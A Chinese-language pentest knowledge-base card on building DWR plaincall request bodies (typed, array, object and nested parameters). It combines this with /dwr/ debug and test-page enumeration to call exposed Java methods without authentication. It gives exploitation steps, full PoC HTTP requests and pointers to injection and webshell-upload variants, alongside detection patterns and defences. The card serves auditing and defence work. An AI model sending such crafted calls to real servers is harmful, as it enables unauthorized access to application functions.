---
id: web-java-framework-dwr-plaincall-complex-array-object-param-construction
title: DWR 调用报文复杂参数构造：c0-eN 引用变量 + array:[reference:c0-e1,…] + Object_Object:{字段:reference:c0-eN}，配 /dwr/ 模块列表与 /dwr/test/<类> 测试页枚举后对任意暴露方法造合法调用
type: scenario
domain: web
path: web/java/framework
technique: dwr-plaincall-complex-param-construction
tags:
- java
- dwr
- plaincall
- payload-construction
- array
- object
- reference
- debug
- audit
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1470
  verified_at: '2026-12-21T13:09:10+08:00'
  notes: 已对照原文及 img01-09 核对：plaincall 报文骨架、c0-eN 引用、array/Object_Object 语法、complexparams 嵌套示例与 /dwr/ debug 模块列表、/dwr/test 测试页均与原文一致；作者 handle 已匿名化为 alice/bob/carol；原文未给受影响版本，未设 affected_versions。
url: /docs/web/java/framework/web-java-framework-dwr-plaincall-complex-array-object-param-construction/
draft: false
kb_aliases:
- DWR 复杂参数构造
- c0-e1 reference 语法
- Object_Object 对象参数
- DWR array 参数构造
- DWR 嵌套参数报文
- DWR test 页面 Execute
---

## 一句话结论

DWR 暴露方法的调用报文是 `key=value` 行，参数按类型构造：简单类型 `c0-param0=string:abcd` / `number:1234`；数组先定义元素 `c0-e1=number:1`…`c0-e4=number:4`，再 `c0-param0=array:[reference:c0-e1,reference:c0-e2,reference:c0-e3,reference:c0-e4]`；对象先定义字段值 `c0-e1=string:alice`，再 `c0-param0=Object_Object:{name:reference:c0-e1}`；多参数/嵌套方法（数组、对象数组等）把各类引用混排即可。配合原文的默认配置问题（`debug=true` 未关，`/dwr/` 列出「Modules known to DWR」、`/dwr/test/<scriptName>` 测试页直接给出方法名与 Execute 按钮，默认 `/dwr/` 与 `/exec/` 路径可猜），审计时能对任意暴露的方法（含对象/数组参数）构造出合法的未授权调用。

## 原理

- **报文骨架**：`callCount=1`、`nextReverseAjaxIndex=0`、`c0-scriptName=<javascript 名>`、`c0-methodName=<方法名>`、`c0-id=0`、`c0-paramN=<值>`、`batchId=<n>`、`instanceId=0`、`page=<页面>`、`scriptSessionId=<会话串>`；POST 到 `/dwr/call/plaincall/<scriptName>.<methodName>.dwr`（原文调用形式）。`callCount` 表示一批里调用的方法数（多方法时为 `c0-*`/`c1-*`…）。
- **类型前缀**：`string:`、`number:`、`boolean:` 等（原文示例 string/number）；数字参数写 `number:1234`。
- **数组**：`c0-paramK=array:[reference:c0-e1,reference:c0-e2,…]`，元素由 `c0-eN=<类型>:<值>` 逐条定义。
- **对象**：`c0-paramK=Object_Object:{字段:reference:c0-eN}`，字段值同样用 `c0-eN` 预先定义；原文示例为 `UserBean{name}` 的 `Object_Object:{name:reference:c0-e1}`。
- **嵌套/多参数**：原文 `intAndStringAndArrayAndObjTest(int a, String b, int[] as, String[] bs, UserBean user, UserBean[] users)` 依次写 `c0-param0`=number、`c0-param1`=string、`c0-param2`=array（int）、`c0-param3`=array（string）、`c0-param4`=Object_Object、`c0-param5`=array 且元素是 `c0-e10/c0-e12/c0-e14` 三个 `Object_Object` 引用。
- **文件参数**：方法参数含 `InputStream` 时，请求改为 multipart/form-data 的 `/dwr/call/htmlcall/<scriptName>.<methodName>.dwr`，`c0-param0` 是带 `filename`/`Content-Type` 的文件部件，`c0-param1=string:C%3A%5Cfakepath%5Cup.gif` 之类的文件名字段（详见关联的上传卡）。
- **为什么要会构造**：DWR 暴露的 Java 方法参数常是业务对象/数组（如 `addUser(UserBean)`），POST 表单或普通 string 参数无法命中；`dwr.xml` 的 `<convert converter="bean">` 允许把 JS 对象转成对应 JavaBean，只要能拼出 `Object_Object`/`array` 引用语法，就能把任意字段值送进方法内部。
- **默认配置**：官方 web.xml 示例里 `debug=true`（注释写着 This should NEVER be present in live）、`/dwr/*`（以及默认 `/exec/`）路径可猜；原文称「里面的每一个接口都可以通过浏览器抓包获取，常规意识下这些第三方调用未授权的概率几乎可以达到百分之百」。

## 触发条件

- 目标 Java Web 应用部署了 DWR（`dwr.xml` 中 `<create creator="new" javascript="..."><param name="class" .../></create>` 暴露了类与方法）。
- `debug=true` 未关闭：`/dwr/` 返回模块列表、`/dwr/test/<scriptName>` 返回方法测试页（或可从 `/dwr/interface/<scriptName>.js`、页面 JS 获取方法名与参数个数）。
- 目标方法参数为数组/对象/嵌套类型，需要按类型构造报文才能调用。
- DWR servlet 未被登录过滤器覆盖（匿名可达）。

## 利用步骤

1. 访问 `http://host:8080/dwr/`，页面「Modules known to DWR」列出各模块（javascript 名，如 commonparams、arrayparams、objecttest、complexparams、filtest）；访问 `/dwr/test/<scriptName>` 进入测试页（「Methods For: …」），页面列出 `inTest(123) Execute`、`stringTest("") Execute` 等输入框与 Execute 按钮。
2. 或在业务页面点按钮触发正常调用，抓 `POST /dwr/call/plaincall/<scriptName>.<methodName>.dwr` 的报文作为模板（前面带 `callCount`… 的键值行）。
3. 简单参数：`c0-param0=string:<值>` 或 `number:<值>`。
4. 数组参数：为每个元素写 `c0-eN=number:<x>`/`string:<s>`，`c0-paramK=array:[reference:c0-e1,reference:c0-e2,…]`。
5. 对象参数：为字段写 `c0-eN=string:<值>`，`c0-paramK=Object_Object:{字段名:reference:c0-eN}`。
6. 多参数/嵌套：按签名顺序写 `c0-param0..c0-paramN`，数组元素为对象时用 `c0-eX=Object_Object:{字段:reference:c0-eN}` 定义再在 `array:[…]` 中引用（原文 complexparams 示例）。
7. 文件参数：改 multipart/form-data 发 `/dwr/call/htmlcall/<scriptName>.<methodName>.dwr`，`c0-param0` 放文件部件、`c0-param1=string:<文件名>`。
8. 把其中可控字段换成测试载荷（注入串、越权 id、恶意文件名）验证未授权调用；原文建议「如果参数构造有不确定因素，可以把对应的 dwr 接口空实现，然后转接到自己本地模拟的代码」来对照验证。

## PoC

```text
# 简单类型：commonparams.stringTest(String)
POST /dwr/call/plaincall/commonparams.stringTest.dwr HTTP/1.1
Content-Type: text/plain

callCount=1
nextReverseAjaxIndex=0
c0-scriptName=commonparams
c0-methodName=stringTest
c0-id=0
c0-param0=string:abcd
batchId=0
instanceId=0
page=%2F
scriptSessionId=J2YAzcntFgQYepoW~g!fuZdxeAR6Qy4ho9m/JZRRo9m-dCmbaYdn5

# 数组：arrayparams.strArrayTest(String[])；数字数组用 c0-eN=number:x
callCount=1
nextReverseAjaxIndex=0
c0-scriptName=arrayparams
c0-methodName=strArrayTest
c0-id=0
c0-e1=string:a
c0-e2=string:b
c0-e3=string:c
c0-e4=string:d
c0-param0=array:[reference:c0-e1,reference:c0-e2,reference:c0-e3,reference:c0-e4]
batchId=1
instanceId=0
page=%2Farrtest.jsp
scriptSessionId=J2YAzcntFgQYepoW~g!fuZdxeAR6Qy4ho9m/WNnUo9m-uxKcm4x0i

# 对象：objecttest.addUser(UserBean)
callCount=1
nextReverseAjaxIndex=0
c0-scriptName=objecttest
c0-methodName=addUser
c0-id=0
c0-e1=string:alice
c0-param0=Object_Object:{name:reference:c0-e1}
batchId=1
instanceId=0
page=%2Fobjtest.jsp
scriptSessionId=J2YAzcntFgQYepoW~g!fuZdxeAR6Qy4ho9m/Y*v$o9m-3BE1kSgDb

# 复杂：complexparams.intAndStringAndArrayAndObjTest(int,String,int[],String[],UserBean,UserBean[])
callCount=1
nextReverseAjaxIndex=0
c0-scriptName=complexparams
c0-methodName=intAndStringAndArrayAndObjTest
c0-id=0
c0-param0=number:1234
c0-param1=string:abcd
c0-e1=number:1
c0-e2=number:2
c0-e3=number:3
c0-e4=number:4
c0-param2=array:[reference:c0-e1,reference:c0-e2,reference:c0-e3,reference:c0-e4]
c0-e5=string:a
c0-e6=string:b
c0-e7=string:c
c0-e8=string:d
c0-param3=array:[reference:c0-e5,reference:c0-e6,reference:c0-e7,reference:c0-e8]
c0-e9=string:alice
c0-param4=Object_Object:{name:reference:c0-e9}
c0-e11=string:alice
c0-e10=Object_Object:{name:reference:c0-e11}
c0-e13=string:bob
c0-e12=Object_Object:{name:reference:c0-e13}
c0-e15=string:carol
c0-e14=Object_Object:{name:reference:c0-e15}
c0-param5=array:[reference:c0-e10,reference:c0-e12,reference:c0-e14]
batchId=0
instanceId=0
page=%2Fcomplextest.jsp
scriptSessionId=J2YAzcntFgQYepoW~g!fuZdxeAR6Qy4ho9m/uwpcp9m-VQn1SkeIe
```

说明：以上报文来自原文各节浏览器抓包；发往 `/dwr/call/plaincall/<任意>.<方法>.dwr` 的路径段只是形式，服务端按 `c0-scriptName`/`c0-methodName` 分发。文件上传（InputStream 参数）的 multipart 报文示例见原文 filtest.upload 一节与关联卡 `[[web-java-framework-dwr-plaincall-upload-inputstream-webshell]]`。

## 变体与关联

- 关联 `[[web-java-framework-dwr-debug-index-exec-unauth-method-invoke]]`：`/dwr/` debug 索引与 `/dwr/exec/<类>.<方法>.dwr` 未授权调用。
- 关联 `[[web-java-framework-dwr-plaincall-interface-js-unauth-config-leak]]`：plaincall 任意路径 + interface js 枚举方法（无参 getter）。
- 关联 `[[web-java-framework-dwr-plaincall-upload-inputstream-webshell]]`：multipart 文件参数（c0-param0 文件部件 + c0-param1 文件名）上传 webshell。
- 关联 `[[web-generic-sqli-dwr-typed-param-injection-point]]`：把注入载荷放进 `c0-param0=string:` 之后。
- 关联 `[[web-java-framework-dwr-sql-exception-full-statement-disclosure]]`：调用触发的 SQL 异常回显。
- 变体：`xml=true` 让响应返回 XML；`exec` 路径与 plaincall 报文格式基本一致（入口不同）；`/dwr/htmlcall/` 用于文件/表单类参数；`c0-eN` 引用也可用于给同一对象复用多个字段。
- 边界：`debug=false` 且 `interface/*.js` 不可读时枚举困难；`dwr.xml` 只 include 无参/无副作用方法；DWR servlet 被鉴权覆盖时未授权调用失效。

## 检测与防御

- 检测：匿名访问 `/dwr/`、`/dwr/test/*`、`/dwr/interface/*.js`；`/dwr/call/plaincall/*`、`/dwr/call/htmlcall/*` POST 体含 `c0-scriptName=`、`c0-methodName=`、`c0-param`、`c0-e`、`Object_Object`、`reference:`；对同一端点遍历方法名/参数。
- 防御：生产设 `debug=false`、删除测试页；`dwr.xml` 用 `<include>/<exclude>` 收紧暴露方法，不暴露以对象/数组为入参的业务写方法给未认证调用者；DWR servlet 纳入统一鉴权；对 `Object_Object`/`array` 等报文做结构校验与参数白名单；WAF 告警 `c0-param`/`c0-e` 特征。
